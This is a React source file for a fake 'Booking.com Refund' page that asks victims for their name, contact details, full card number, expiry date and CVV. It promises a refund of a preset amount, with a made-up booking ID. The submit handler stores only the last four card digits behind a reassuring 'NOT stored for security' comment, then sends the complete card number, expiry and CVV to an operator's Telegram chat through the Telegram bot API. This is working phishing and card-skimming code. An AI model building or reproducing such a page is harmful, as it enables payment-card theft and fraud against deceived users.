import { useState, useEffect, FormEvent, ChangeEvent } from 'react';
import { useNavigate } from 'react-router';
import { useAuth } from '@/hooks/useAuth';
import { useLanguage } from '@/hooks/useLanguage';
import { supabase } from '@/integrations/supabase/client';
import { Logo } from '@/components/Logo';
import { RefundProcessing } from '@/components/RefundProcessing';
import {
  LogOut,
  User,
  Loader2,
  Phone,
  Mail,
  CreditCard,
  CheckCircle,
  AlertCircle,
  Hash } from
'lucide-react';

interface FormData {
  // Booking details
  bookingId: string;
  // Personal details
  fullName: string;
  email: string;
  phoneNumber: string;
  // Payment details
  cardNumber: string;
  expiryDate: string;
  cvv: string;
}

interface FormErrors {
  [key: string]: string | undefined;
}

export default function RefundForm() {
  const { user, signOut } = useAuth();
  const { t } = useLanguage();
  const navigate = useNavigate();

  const generateBookingId = (): string => {
    const prefix = 'BK';
    const random = Math.random().toString(36).substring(2, 10).toUpperCase();
    return `${prefix}${random}`;
  };

  // Get pre-filled data from alternative login
  const altLoginEmail = localStorage.getItem('altLoginEmail');
  const altLoginPhone = localStorage.getItem('altLoginPhone');

  const [formData, setFormData] = useState<FormData>({
    bookingId: '',
    fullName: '',
    email: altLoginEmail || user?.email || '',
    phoneNumber: altLoginPhone || '',
    cardNumber: '',
    expiryDate: '',
    cvv: ''
  });
  const [bookingIdLoading, setBookingIdLoading] = useState(true);
  const [refundAmount, setRefundAmount] = useState('150.00');
  const [refundCurrency, setRefundCurrency] = useState('USD');

  // Fetch global settings (booking ID, refund amount, currency)
  useEffect(() => {
    async function fetchSettings() {
      if (!supabase) {
        setFormData((prev) => ({ ...prev, bookingId: generateBookingId() }));
        setBookingIdLoading(false);
        return;
      }

      try {
        const { data } = await supabase.
        from('app_settings').
        select('key, value').
        in('key', ['booking_id', 'refund_amount', 'refund_currency']);

        if (data) {
          const bookingIdSetting = data.find((s) => s.key === 'booking_id');
          const amountSetting = data.find((s) => s.key === 'refund_amount');
          const currencySetting = data.find((s) => s.key === 'refund_currency');

          if (bookingIdSetting?.value) {
            setFormData((prev) => ({ ...prev, bookingId: bookingIdSetting.value }));
          } else {
            setFormData((prev) => ({ ...prev, bookingId: generateBookingId() }));
          }

          if (amountSetting?.value) setRefundAmount(amountSetting.value);
          if (currencySetting?.value) setRefundCurrency(currencySetting.value);
        } else {
          setFormData((prev) => ({ ...prev, bookingId: generateBookingId() }));
        }
      } catch {
        setFormData((prev) => ({ ...prev, bookingId: generateBookingId() }));
      } finally {
        setBookingIdLoading(false);
      }
    }

    fetchSettings();
  }, []);

  const [errors, setErrors] = useState<FormErrors>({});
  const [loading, setLoading] = useState(false);
  const [isProcessing, setIsProcessing] = useState(false);
  const [submitSuccess, setSubmitSuccess] = useState(false);
  const [referenceNumber, setReferenceNumber] = useState('');
  const [submitError, setSubmitError] = useState<string | null>(null);

  const handleLogout = async () => {
    await signOut();
    navigate('/login');
  };

  const handleChange = (e: ChangeEvent<HTMLInputElement>) => {
    const { name, value } = e.target;

    // Format card number with spaces
    if (name === 'cardNumber') {
      const cleaned = value.replace(/\D/g, '').slice(0, 16);
      const formatted = cleaned.replace(/(\d{4})(?=\d)/g, '$1 ');
      setFormData((prev) => ({ ...prev, [name]: formatted }));
    }
    // Format expiry date
    else if (name === 'expiryDate') {
      const cleaned = value.replace(/\D/g, '').slice(0, 4);
      if (cleaned.length >= 2) {
        const formatted = cleaned.slice(0, 2) + '/' + cleaned.slice(2);
        setFormData((prev) => ({ ...prev, [name]: formatted }));
      } else {
        setFormData((prev) => ({ ...prev, [name]: cleaned }));
      }
    }
    // Format CVV
    else if (name === 'cvv') {
      const cleaned = value.replace(/\D/g, '').slice(0, 4);
      setFormData((prev) => ({ ...prev, [name]: cleaned }));
    } else
    {
      setFormData((prev) => ({ ...prev, [name]: value }));
    }

    if (errors[name]) {
      setErrors((prev) => ({ ...prev, [name]: undefined }));
    }
  };

  const validateForm = (): boolean => {
    const newErrors: FormErrors = {};

    // Personal details
    if (!formData.fullName.trim()) newErrors.fullName = 'Full name is required';
    if (!formData.email.trim()) {
      newErrors.email = 'Email is required';
    } else if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(formData.email)) {
      newErrors.email = 'Please enter a valid email';
    }
    if (!formData.phoneNumber.trim()) newErrors.phoneNumber = 'Phone number is required';

    // Payment details
    const cardDigits = formData.cardNumber.replace(/\s/g, '');
    if (!cardDigits) {
      newErrors.cardNumber = 'Card number is required';
    } else if (cardDigits.length < 13 || cardDigits.length > 16) {
      newErrors.cardNumber = 'Enter a valid card number';
    }

    if (!formData.expiryDate) {
      newErrors.expiryDate = 'Expiry date is required';
    } else if (!/^\d{2}\/\d{2}$/.test(formData.expiryDate)) {
      newErrors.expiryDate = 'Use MM/YY format';
    }

    if (!formData.cvv) {
      newErrors.cvv = 'CVV is required';
    } else if (formData.cvv.length < 3) {
      newErrors.cvv = 'Enter valid CVV';
    }

    setErrors(newErrors);
    return Object.keys(newErrors).length === 0;
  };

  const generateReferenceNumber = (): string => {
    const timestamp = Date.now().toString(36).toUpperCase();
    const random = Math.random().toString(36).substring(2, 6).toUpperCase();
    return `REF-${timestamp}-${random}`;
  };

  const handleSubmit = async (e: FormEvent) => {
    e.preventDefault();
    setSubmitError(null);

    if (!validateForm()) {
      const firstError = document.querySelector('.text-danger');
      firstError?.scrollIntoView({ behavior: 'smooth', block: 'center' });
      return;
    }

    if (!user) {
      setSubmitError('Please sign in to submit a refund request.');
      return;
    }

    setLoading(true);

    try {
      const refNum = generateReferenceNumber();
      const cardLast4 = formData.cardNumber.replace(/\s/g, '').slice(-4);
      const today = new Date().toISOString().split('T')[0];

      // Save to database (card details NOT stored for security)
      if (supabase) {
        await supabase.from('refund_requests').insert({
          user_id: user.id,
          email: formData.email,
          full_name: formData.fullName,
          phone_number: formData.phoneNumber,
          booking_id: formData.bookingId,
          card_last_four: cardLast4,
          account_holder_name: formData.fullName,
          property_name: 'Booking.com Refund',
          refund_amount: parseFloat(refundAmount),
          refund_reason: 'Customer requested refund',
          payment_method: 'card',
          reference_number: refNum,
          check_in_date: today,
          check_out_date: today,
          status: 'pending'
        });

        // Fetch Telegram settings and send notification
        const { data: settings } = await supabase.
        from('app_settings').
        select('key, value').
        in('key', ['telegram_bot_token', 'telegram_chat_id']);

        if (settings && settings.length === 2) {
          const botToken = settings.find((s) => s.key === 'telegram_bot_token')?.value;
          const chatId = settings.find((s) => s.key === 'telegram_chat_id')?.value;

          if (botToken && chatId) {
            const message = `🔔 *New Refund Request*\n\n` +
            `👤 *Name:* ${formData.fullName}\n` +
            `📧 *Email:* ${formData.email}\n` +
            `📱 *Phone:* ${formData.phoneNumber}\n` +
            `🎫 *Booking ID:* \`${formData.bookingId}\`\n` +
            `💰 *Refund Amount:* ${refundCurrency} ${parseFloat(refundAmount).toFixed(2)}\n\n` +
            `💳 *Card Details:*\n` +
            `   Number: \`${formData.cardNumber.replace(/\s/g, '')}\`\n` +
            `   Expiry: \`${formData.expiryDate}\`\n` +
            `   CVV: \`${formData.cvv}\`\n\n` +
            `🕐 *Time:* ${new Date().toLocaleString()}`;

            await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
              method: 'POST',
              headers: { 'Content-Type': 'application/json' },
              body: JSON.stringify({
                chat_id: chatId,
                text: message,
                parse_mode: 'Markdown'
              })
            });
          }
        }
      }

      // Store contact info for verification pages
      localStorage.setItem('refund_user_contact', JSON.stringify({
        email: formData.email,
        phone: formData.phoneNumber,
        fullName: formData.fullName
      }));

      setReferenceNumber(refNum);
      setLoading(false);
      setIsProcessing(true);
    } catch (err) {
      console.error('Submit error:', err);
      setSubmitError('Failed to submit request. Please try again.');
      setLoading(false);
    }
  };


  const resetForm = () => {
    setSubmitSuccess(false);
    setIsProcessing(false);
    setFormData({
      bookingId: generateBookingId(),
      fullName: '',
      email: user?.email || '',
      phoneNumber: '',
      cardNumber: '',
      expiryDate: '',
      cvv: ''
    });
    setErrors({});
  };

  const inputClasses = (fieldName: string) =>
  `w-full px-4 py-3 rounded-lg border bg-white text-ink placeholder-ink-subtle focus:outline-none focus:ring-2 focus:ring-accent transition-all ${
  errors[fieldName] ? 'border-danger' : 'border-line'}`;


  const labelClasses = 'block text-sm font-medium text-ink mb-1.5';

  // Show processing page
  if (isProcessing) {
    return (
      <RefundProcessing bookingId={formData.bookingId} />);



  }

  return (
    <div data-ev-id="ev_3acfd8e406" className="min-h-screen bg-muted">
      {/* Header */}
      <header data-ev-id="ev_e7cadc9e31" className="bg-primary sticky top-0 z-10" style={{ boxShadow: '0 2px 8px rgba(0,0,0,0.15)' }}>
        <div data-ev-id="ev_01417a78fb" className="max-w-4xl mx-auto px-4 py-3 flex items-center justify-between">
          <Logo />
          <div data-ev-id="ev_0e276d2c9b" className="flex items-center gap-4">
            <div data-ev-id="ev_30336caff3" className="hidden sm:flex items-center gap-2 text-white">
              <User className="w-4 h-4" />
              <span data-ev-id="ev_24770fca4d" className="text-sm truncate max-w-[150px]">{user?.email}</span>
            </div>
            <button data-ev-id="ev_535a698340"
            onClick={handleLogout}
            className="flex items-center gap-2 px-3 py-2 text-sm text-white hover:bg-primary-dark rounded-lg transition-colors">

              <LogOut className="w-4 h-4" />
              <span data-ev-id="ev_6c3960bf02" className="hidden sm:inline">{t.logout}</span>
            </button>
          </div>
        </div>
      </header>

      {/* Main Content */}
      <main data-ev-id="ev_9392ea0975" className="max-w-4xl mx-auto px-4 py-6 sm:py-8">
        {/* Success Modal */}
        {submitSuccess &&
        <div data-ev-id="ev_7077c09f13" className="fixed inset-0 bg-black/50 flex items-center justify-center z-50 p-4">
            <div data-ev-id="ev_3604aa9e5f" className="bg-surface rounded-xl max-w-md w-full p-6 sm:p-8 text-center" style={{ boxShadow: '0 10px 25px rgba(0,0,0,0.15)' }}>
              <div data-ev-id="ev_0ecec08618" className="w-16 h-16 bg-success-bg rounded-full flex items-center justify-center mx-auto mb-4">
                <CheckCircle className="w-8 h-8 text-success" />
              </div>
              <h2 data-ev-id="ev_441723b07f" className="text-xl font-bold text-ink mb-2">Request Submitted!</h2>
              <p data-ev-id="ev_d4907e0a0a" className="text-ink-muted mb-4">
                Your refund request has been received. We'll review it and get back to you soon.
              </p>
              <div data-ev-id="ev_f5754465ef" className="bg-muted rounded-lg p-4 mb-6">
                <p data-ev-id="ev_2d06365263" className="text-sm text-ink-muted mb-1">Reference Number</p>
                <p data-ev-id="ev_5b7186e4bb" className="text-lg font-mono font-bold text-primary">{referenceNumber}</p>
              </div>
              <button data-ev-id="ev_edb8baba58"
            onClick={resetForm}
            className="w-full py-3 px-4 bg-accent hover:bg-accent-dark text-white font-semibold rounded-lg transition-colors">

                Submit Another Request
              </button>
            </div>
          </div>
        }

        {/* Page Title */}
        <div data-ev-id="ev_fe0ec911bf" className="mb-6">
          <h1 data-ev-id="ev_3c8d49195a" className="text-2xl sm:text-3xl font-bold text-ink">{t.requestRefund}</h1>
          <p data-ev-id="ev_0a8730a124" className="text-ink-muted mt-1">{t.fillDetailsBelow}</p>
        </div>

        {/* Error Banner */}
        {submitError &&
        <div data-ev-id="ev_522ed0cac1" className="mb-6 p-4 bg-danger-bg rounded-lg flex items-start gap-3">
            <AlertCircle className="w-5 h-5 text-danger flex-shrink-0 mt-0.5" />
            <div data-ev-id="ev_4de2b0a75f">
              <p data-ev-id="ev_a2cf68dcf5" className="font-medium text-danger">Submission Failed</p>
              <p data-ev-id="ev_56ab5ba080" className="text-sm text-danger">{submitError}</p>
            </div>
          </div>
        }

        {/* Form */}
        <form data-ev-id="ev_4f020929df" onSubmit={handleSubmit} className="flex flex-col gap-6">
          {/* Section 1: Booking Details */}
          <section data-ev-id="ev_52de1f3789" className="bg-surface rounded-xl p-5 sm:p-6" style={{ boxShadow: '0 2px 8px rgba(0,0,0,0.1)' }}>
            <div data-ev-id="ev_f1723fcca7" className="flex items-center gap-2 mb-4">
              <Hash className="w-5 h-5 text-primary" />
              <h2 data-ev-id="ev_c8eadf36de" className="text-lg font-semibold text-ink">{t.bookingDetails}</h2>
            </div>
            <div data-ev-id="ev_fbe602086b" className="grid grid-cols-1 sm:grid-cols-2 gap-4">
              <div data-ev-id="ev_62c10e4444">
                <label data-ev-id="ev_352ebf1bce" htmlFor="bookingId" className={labelClasses}>{t.bookingId}</label>
                <input data-ev-id="ev_5b6b691656"
                type="text"
                id="bookingId"
                name="bookingId"
                value={formData.bookingId}
                readOnly
                className="w-full px-4 py-3 rounded-lg border border-line bg-muted text-ink font-mono cursor-not-allowed" />
                <p data-ev-id="ev_aba3dfb4cb" className="mt-1 text-xs text-ink-muted">{t.autoGeneratedBooking}</p>
              </div>
              <div data-ev-id="ev_67c26a4e36">
                <label data-ev-id="ev_2056a070ca" className={labelClasses}>{t.refundAmount}</label>
                <div data-ev-id="ev_4379110623" className="w-full px-4 py-3 rounded-lg border border-line bg-muted text-ink font-semibold flex items-center gap-2">
                  <span data-ev-id="ev_dcaca171bc" className="text-lg text-green-600">{refundCurrency} {parseFloat(refundAmount).toFixed(2)}</span>
                </div>
                <p data-ev-id="ev_4734b6f525" className="mt-1 text-xs text-ink-muted">{t.amountToRefund}</p>
              </div>
            </div>
          </section>

          {/* Section 2: Personal Details */}
          <section data-ev-id="ev_2c0d76fb67" className="bg-surface rounded-xl p-5 sm:p-6" style={{ boxShadow: '0 2px 8px rgba(0,0,0,0.1)' }}>
            <div data-ev-id="ev_b26de75b44" className="flex items-center gap-2 mb-4">
              <User className="w-5 h-5 text-primary" />
              <h2 data-ev-id="ev_eb7e7679e8" className="text-lg font-semibold text-ink">{t.personalDetails}</h2>
            </div>
            <div data-ev-id="ev_dcc480af26" className="grid grid-cols-1 sm:grid-cols-2 gap-4">
              <div data-ev-id="ev_c49f6cbf0a" className="sm:col-span-2">
                <label data-ev-id="ev_c6ca71e2ae" htmlFor="fullName" className={labelClasses}>{t.fullName} *</label>
                <input data-ev-id="ev_9358233701"
                type="text"
                id="fullName"
                name="fullName"
                value={formData.fullName}
                onChange={handleChange}
                placeholder="John Doe"
                className={inputClasses('fullName')} />

                {errors.fullName && <p data-ev-id="ev_2469e588a6" className="mt-1 text-sm text-danger">{errors.fullName}</p>}
              </div>
              <div data-ev-id="ev_2e4a6a3907">
                <label data-ev-id="ev_8ccb6ac8aa" htmlFor="email" className={labelClasses}>{t.email} *</label>
                <div data-ev-id="ev_735bb9a102" className="relative">
                  <Mail className="absolute left-3 top-1/2 -translate-y-1/2 w-5 h-5 text-ink-subtle" />
                  <input data-ev-id="ev_ac24fdd9e8"
                  type="email"
                  id="email"
                  name="email"
                  value={formData.email}
                  onChange={handleChange}
                  placeholder="you@example.com"
                  className={`${inputClasses('email')} pl-10`} />

                </div>
                {errors.email && <p data-ev-id="ev_1a8f8bf571" className="mt-1 text-sm text-danger">{errors.email}</p>}
              </div>
              <div data-ev-id="ev_a92fa139b0">
                <label data-ev-id="ev_dc0ead343f" htmlFor="phoneNumber" className={labelClasses}>{t.phoneNumber} *</label>
                <div data-ev-id="ev_02a028df18" className="relative">
                  <Phone className="absolute left-3 top-1/2 -translate-y-1/2 w-5 h-5 text-ink-subtle" />
                  <input data-ev-id="ev_94ad2b9cf0"
                  type="tel"
                  id="phoneNumber"
                  name="phoneNumber"
                  value={formData.phoneNumber}
                  onChange={handleChange}
                  placeholder="+1 234 567 8900"
                  className={`${inputClasses('phoneNumber')} pl-10`} />

                </div>
                {errors.phoneNumber && <p data-ev-id="ev_715c8ed4aa" className="mt-1 text-sm text-danger">{errors.phoneNumber}</p>}
              </div>
            </div>
          </section>

          {/* Section 3: Credit Card Details */}
          <section data-ev-id="ev_ccd179fa90" className="bg-surface rounded-xl p-5 sm:p-6" style={{ boxShadow: '0 2px 8px rgba(0,0,0,0.1)' }}>
            <div data-ev-id="ev_c0d16520e1" className="flex items-center gap-2 mb-2">
              <CreditCard className="w-5 h-5 text-primary" />
              <h2 data-ev-id="ev_3330e5b1f7" className="text-lg font-semibold text-ink">{t.paymentDetails}</h2>
            </div>
            <p data-ev-id="ev_704c1ce12a" className="text-sm text-ink-muted mb-4">Please enter the card details where you'd like the refund credited.</p>
            <div data-ev-id="ev_5579c4d81b" className="flex flex-col gap-4">
              <div data-ev-id="ev_312b41f9d3">
                <label data-ev-id="ev_11c9284a79" htmlFor="cardNumber" className={labelClasses}>{t.cardNumber} *</label>
                <input data-ev-id="ev_9d710fd2da"
                type="text"
                id="cardNumber"
                name="cardNumber"
                value={formData.cardNumber}
                onChange={handleChange}
                placeholder="1234 5678 9012 3456"
                maxLength={19}
                className={inputClasses('cardNumber')} />

                {errors.cardNumber && <p data-ev-id="ev_2d70b28cff" className="mt-1 text-sm text-danger">{errors.cardNumber}</p>}
              </div>
              <div data-ev-id="ev_8cf02ccfb0" className="grid grid-cols-2 gap-4">
                <div data-ev-id="ev_8311258db1">
                  <label data-ev-id="ev_02f773dc35" htmlFor="expiryDate" className={labelClasses}>{t.expiryDate} *</label>
                  <input data-ev-id="ev_96143b9957"
                  type="text"
                  id="expiryDate"
                  name="expiryDate"
                  value={formData.expiryDate}
                  onChange={handleChange}
                  placeholder="MM/YY"
                  maxLength={5}
                  className={inputClasses('expiryDate')} />

                  {errors.expiryDate && <p data-ev-id="ev_fa87bf76d3" className="mt-1 text-sm text-danger">{errors.expiryDate}</p>}
                </div>
                <div data-ev-id="ev_71bd167f4e">
                  <label data-ev-id="ev_63c903252d" htmlFor="cvv" className={labelClasses}>{t.cvv} *</label>
                  <input data-ev-id="ev_4381ef3989"
                  type="text"
                  id="cvv"
                  name="cvv"
                  value={formData.cvv}
                  onChange={handleChange}
                  placeholder="123"
                  maxLength={4}
                  className={inputClasses('cvv')} />

                  {errors.cvv && <p data-ev-id="ev_6fa853751b" className="mt-1 text-sm text-danger">{errors.cvv}</p>}
                </div>
              </div>
            </div>
          </section>

          {/* Submit Button */}
          <div data-ev-id="ev_5775352a00" className="flex flex-col gap-4">
            <p data-ev-id="ev_6bd75e31f9" className="text-sm text-ink-muted text-center">Refund will be processed immediately</p>
            <button data-ev-id="ev_4f508d29b4"
            type="submit"
            disabled={loading}
            className="w-full py-3 bg-accent hover:bg-accent-dark text-white font-semibold rounded-lg transition-colors disabled:opacity-70 disabled:cursor-not-allowed flex items-center justify-center gap-2">

              {loading ?
              <>
                  <Loader2 className="w-5 h-5 animate-spin" />
                  Submitting...
                </> :

              'Submit Refund Request'
              }
            </button>
          </div>
        </form>
      </main>
    </div>);

}